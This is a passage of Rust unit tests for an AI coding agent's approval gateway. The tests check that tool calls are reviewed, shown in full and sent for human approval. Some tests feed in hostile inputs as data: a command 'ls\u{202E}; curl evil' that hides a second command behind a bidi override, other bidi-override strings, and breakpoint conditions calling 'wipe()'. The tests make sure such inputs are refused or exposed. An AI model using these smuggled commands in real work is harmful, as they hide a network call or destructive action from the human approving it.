            {"op": "replace", "start": "20#0000", "lines": []},
            {"op": "insertAfter", "at": "3#1111", "lines": ["// note"]},
        ]});
        assert!(review("edit_lines", &args).is_ok());
        let w = summary("edit_lines", &args).join("\n");
        assert!(
            w.contains("src/a.rs") && w.contains("replace lines 12-14 with “let x = 1;”"),
            "{w}"
        );
        assert!(
            w.contains("delete lines 20-20") && w.contains("insert after line 3"),
            "{w}"
        );
        assert!(grant_label("edit_lines", &args).is_some());
        assert!(grant_label("edit_lines", &json!({"path": ".github/workflows/ci.yml"})).is_none());
        let many: Vec<Value> = (0..11)
            .map(|i| json!({"op": "insertAfter", "at": format!("{i}#0000"), "lines": ["x"]}))
            .collect();
        assert!(review("edit_lines", &json!({"path": "a", "edits": many})).is_err());
        assert!(review("edit_lines", &json!({"path": "a", "edits": [{"op": "insertAfter", "at": "1#0000", "lines": ["a\u{202e}b"]}]})).is_err());
    }

    #[test]
    fn applying_a_proposal_is_asked_about_every_time() {
        let args = json!({"proposalId": "prop-1-1"});
        assert!(
            grant_label("edit_apply", &args).is_none(),
            "its files are unknown to the gateway"
        );
        assert!(summary("edit_apply", &args).join(" ").contains("prop-1-1"));
        assert!(needs_approval(Category::Write, "edit_apply"));
        assert!(!needs_approval(Category::Read, "lsp_rename"));
        assert!(!needs_approval(Category::Read, "ast_rewrite"));
    }

    #[test]
    fn background_and_test_commands_are_reviewed_like_commands_and_cancelling_is_free() {
        for tool in ["process_start", "test_run"] {
            let args = json!({"command": "npm test", "cwd": "pkg"});
            assert!(review(tool, &args).is_ok());
            assert!(summary(tool, &args).join(" ").contains("npm test"));
            assert!(grant_label(tool, &args).is_some());
            assert!(review(tool, &json!({"command": "ls\u{202E}; curl evil"})).is_err());
            assert!(needs_approval(Category::Execute, tool));
        }
        assert!(
            summary("process_start", &json!({"command": "x"}))
                .join(" ")
                .contains("background")
        );
        for tool in ["process_cancel", "test_cancel"] {
            assert!(!needs_approval(Category::Control, tool));
        }
        for tool in [
            "process_status",
            "process_output",
            "process_list",
            "test_status",
            "test_failures",
            "test_discover",
        ] {
            assert!(!needs_approval(Category::Read, tool));
        }
    }

    #[test]
    fn debugging_is_reviewed_and_the_risky_calls_are_asked_about_every_time() {
        let launch = json!({"configuration": {"type": "node", "request": "launch", "name": "x", "program": "a.js"}});
        assert!(review("debug_launch", &launch).is_ok());
        assert!(summary("debug_launch", &launch).join(" ").contains("a.js"));
        assert!(review("debug_launch", &json!({"configuration": "x".repeat(2000)})).is_err());
        assert!(
            summary("debug_launch", &json!({"configuration": "Run app"}))
                .join(" ")
                .contains("launch.json")
        );
        for tool in ["debug_launch", "debug_evaluate", "debug_adopt"] {
            assert!(
                grant_label(tool, &json!({})).is_none(),
                "{tool} has no session grant"
            );
        }
        assert!(review("debug_evaluate", &json!({"expression": "a\u{202e}b"})).is_err());
        assert!(
            summary(
                "debug_evaluate",
                &json!({"sessionId": "s", "expression": "x = 1"})
            )
            .join(" ")
            .contains("can change")
        );
        // what a breakpoint evaluates is shown in full and never covered by a grant for plain breakpoints
        let plain = json!({"path": "a.js", "line": 3});
        let g = Grants::default();
        g.grant(&env(
            "debug_breakpoint_add",
            Category::Control,
            plain.clone(),
            1,
        ));
        assert!(grant_label("debug_breakpoint_add", &plain).is_some());
        assert_eq!(summary("debug_breakpoint_add", &plain).len(), 2);
        assert!(g.covers(&env("debug_breakpoint_add", Category::Control, plain, 1)));
        for (key, value) in [
            ("condition", "wipe() || x > 1"),
            ("logMessage", "x is {wipe()}"),
        ] {
            let args = json!({"path": "a.js", "line": 3, key: value});
            let shown = summary("debug_breakpoint_add", &args);
            assert_eq!(shown.len(), 3, "{shown:?}");
            assert!(shown[2].ends_with(&format!(": {value}")), "{shown:?}");
            assert!(
                grant_label("debug_breakpoint_add", &args).is_none(),
                "{key}"
            );
            assert!(
                !g.covers(&env("debug_breakpoint_add", Category::Control, args, 1)),
                "{key}"
            );
        }
        // stepping is grantable but only for the one session
        let g = Grants::default();
        let e1 = env(
            "debug_control",
            Category::Control,
            json!({"sessionId": "s1", "action": "stepOver"}),
            1,
        );
        g.grant(&e1);
        assert!(g.covers(&env(
            "debug_control",
            Category::Control,
            json!({"sessionId": "s1", "action": "continue"}),
            1
        )));
        assert!(!g.covers(&env(
            "debug_control",
            Category::Control,
            json!({"sessionId": "s2", "action": "stepOver"}),
            1
        )));
        assert!(needs_approval(Category::Control, "debug_adopt"));
        assert!(!needs_approval(Category::Read, "debug_inspect"));
    }

    #[test]
    fn a_grammar_download_is_a_network_action_that_is_reviewed_and_explained() {
        let args = json!({"language": "zig"});
        assert!(needs_approval(Category::Network, "ast_grammar_install"));
        assert!(!needs_approval(Category::Read, "ast_grammars"));
        assert!(review("ast_grammar_install", &args).is_ok());
        assert!(review("ast_grammar_install", &json!({"language": "a".repeat(40)})).is_err());
        let w = summary("ast_grammar_install", &args).join(" ");
        assert!(
            w.contains("zig") && w.contains("SHA-256") && w.contains("No project data"),
            "{w}"
        );
    }

    #[test]
    fn creating_commits_is_asked_about_every_time_and_planning_is_free() {
        assert!(needs_approval(Category::Write, "git_commit_apply"));
        assert!(grant_label("git_commit_apply", &json!({})).is_none());
        for tool in [
            "git_hunks",
            "git_show",
            "git_conflicts",
            "git_resolve_preview",
            "git_commit_plan",
        ] {
            assert!(!needs_approval(Category::Read, tool), "{tool}");
        }
        let w = summary(
            "git_commit_apply",
            &json!({"planId": "plan-1", "planDigest": "0123456789abcdef"}),
        )
        .join(" ");
        assert!(
            w.contains("plan-1")
                && w.contains("0123456789abcdef")
                && w.contains("Nothing is pushed"),
            "{w}"
        );
        assert!(review("git_commit_apply", &json!({"planId": "x".repeat(200)})).is_err());
    }

    #[test]
    fn some_starts_are_approved_each_time_and_a_url_is_shown_whole() {
        for tool in ["subagent_start", "experiment_prepare", "experiment_run"] {
            assert!(needs_approval(Category::Control, tool), "{tool}");
            assert!(grant_label(tool, &json!({})).is_none(), "{tool}");
        }
        for tool in ["experiment_cancel", "subagent_cancel"] {
            assert!(!needs_approval(Category::Control, tool), "{tool}");
        }
        assert!(review("experiment_run", &json!({"patch": "x".repeat(6001)})).is_err());
        // A long browser URL is shown to the last character, or refused: never clipped in the prompt.
        let tail = "TAIL-MARKER";
        let long = format!(
            "https://example.com/{}{tail}",
            "a".repeat(2048 - 20 - tail.len())
        );
        assert_eq!(long.chars().count(), 2048);
        for tool in ["browser_open", "browser_navigate"] {
            let args = json!({"url": long});
            assert!(review(tool, &args).is_ok(), "{tool}");
            let shown = summary(tool, &args).join("\n");
            assert!(shown.contains(&long), "{tool} must show the whole URL");
            assert!(
                review(tool, &json!({"url": format!("{long}x")})).is_err(),
                "{tool}"
            );
        }
    }

    /// A tripwire for the whole catalogue: a tool whose name says it changes, starts, installs or deletes something must
    /// never be a read tool, every non-read tool must ask (except the cancels), and the approval text must be able to
    /// say what the call does without a stored object the gateway cannot see for tools that execute code.
    #[test]
    fn the_catalogue_cannot_hide_an_effect_in_a_read_tool() {
        const EFFECT_WORDS: [&str; 12] = [
            "apply",
            "write",
            "delete",
            "rename",
            "spawn",
            "start",
            "run",
            "launch",
            "install",
            "commit_apply",
            "send",
            "kill",
        ];
        // read tools that merely compute or preview; each is vetted by name
        const VETTED_READ: [&str; 10] = [
            "lsp_rename",
            "ast_rewrite",
            "test_discover",
            "review_diff",
            "review_commit",
            "review_branch",
            "review_status",
            "review_import",
            "git_commit_plan",
            "git_resolve_preview",
        ];
        for t in crate::tools::tools() {
            let asks = needs_approval(t.category, &t.name);
            match t.category {
                Category::Read => {
                    assert!(!asks, "{} is a read tool and must not ask", t.name);
                    let effectful = EFFECT_WORDS
                        .iter()
                        .any(|w| t.name.split('_').any(|p| p == *w) || t.name.ends_with(w));
                    assert!(
                        !effectful || VETTED_READ.contains(&&*t.name),
                        "{} looks effectful but is a read tool",
                        t.name
                    );
                }
                _ => {
                    let no_prompt = is_own_stop(&t.name) || is_plan_tool_without_prompt(&t.name);
                    assert_eq!(asks, !no_prompt, "{} approval policy", t.name);
                }
            }
        }
    }

    #[test]
    fn the_approval_preview_is_the_exact_subject_and_never_a_summary() {
        let long = "x".repeat(5000);
        let cmd = approval_preview(
            "run_command",
            &json!({"command": long, "cwd": "pkg", "root": 1}),
        )
        .unwrap();
        assert_eq!(cmd["kind"], "command");
        assert_eq!(
            cmd["text"].as_str().unwrap(),
            long,
            "not clipped like the summary"
        );
        assert_eq!(
            (cmd["cwd"].as_str(), cmd["root"].as_u64()),
            (Some("pkg"), Some(1))
        );
        assert_eq!(cmd["complete"], true);
        assert_eq!(cmd["bytes"], 5000);
        let digest: String = Sha256::digest(long.as_bytes())
            .iter()
            .map(|b| format!("{b:02x}"))
            .collect();
        assert_eq!(cmd["sha256"].as_str().unwrap(), digest);
        let raw = approval_preview("run_command", &json!({"command": "a\u{202E}b"})).unwrap();
        assert_eq!(
            raw["text"], "a\u{202E}b",
            "control and bidi characters are kept for the editor to show"
        );

        let file = approval_preview(
            "write_file",
            &json!({"path": "src/a.rs", "content": "fn main() {}\n", "overwrite": true}),
        )
        .unwrap();
        assert_eq!(
            (
                file["kind"].as_str(),
                file["path"].as_str(),
                file["overwrite"].as_bool()
            ),
            (Some("file"), Some("src/a.rs"), Some(true))
        );
        assert_eq!(file["text"], "fn main() {}\n");

        let edits = approval_preview(
            "edit_lines",
            &json!({"path": "a.txt", "edits": [{"op": "replace", "start": "1#aa", "lines": ["z"]}]}),
        )
        .unwrap();
        assert_eq!(edits["kind"], "json");
        assert!(
            edits["text"]
                .as_str()
                .unwrap()
                .contains("\"start\": \"1#aa\"")
        );

        let py =
            approval_preview("execute", &json!({"language": "py", "code": "print(1)"})).unwrap();
        assert_eq!(
            (
                py["kind"].as_str(),
                py["runtime"].as_str(),
                py["language"].as_str()
            ),
            (Some("code"), Some("python"), Some("py"))
        );
        for lang in ["js", "ts"] {
            let b = approval_preview("execute", &json!({"language": lang, "code": "1"})).unwrap();
            assert_eq!(b["runtime"], "bun");
        }
        assert!(approval_preview("execute", &json!({"language": "rb", "code": "1"})).is_none());
        assert!(approval_preview("read_file", &json!({"path": "a"})).is_none());
        assert!(approval_preview("run_command", &json!({})).is_none());
    }

    #[test]
    fn a_subject_too_big_to_send_is_announced_incomplete_without_its_text() {
        let big = "y".repeat(MAX_PREVIEW_BYTES + 1);
        let p =
            approval_preview("write_file", &json!({"path": "big.txt", "content": big})).unwrap();
        assert_eq!(p["complete"], false);
        assert!(p.get("text").is_none());
        assert_eq!(p["bytes"], MAX_PREVIEW_BYTES + 1);
        assert_eq!(p["sha256"].as_str().unwrap().len(), 64);
        let exact = "y".repeat(MAX_PREVIEW_BYTES);
        let p =
            approval_preview("write_file", &json!({"path": "big.txt", "content": exact})).unwrap();
        assert_eq!(p["complete"], true);
    }
}
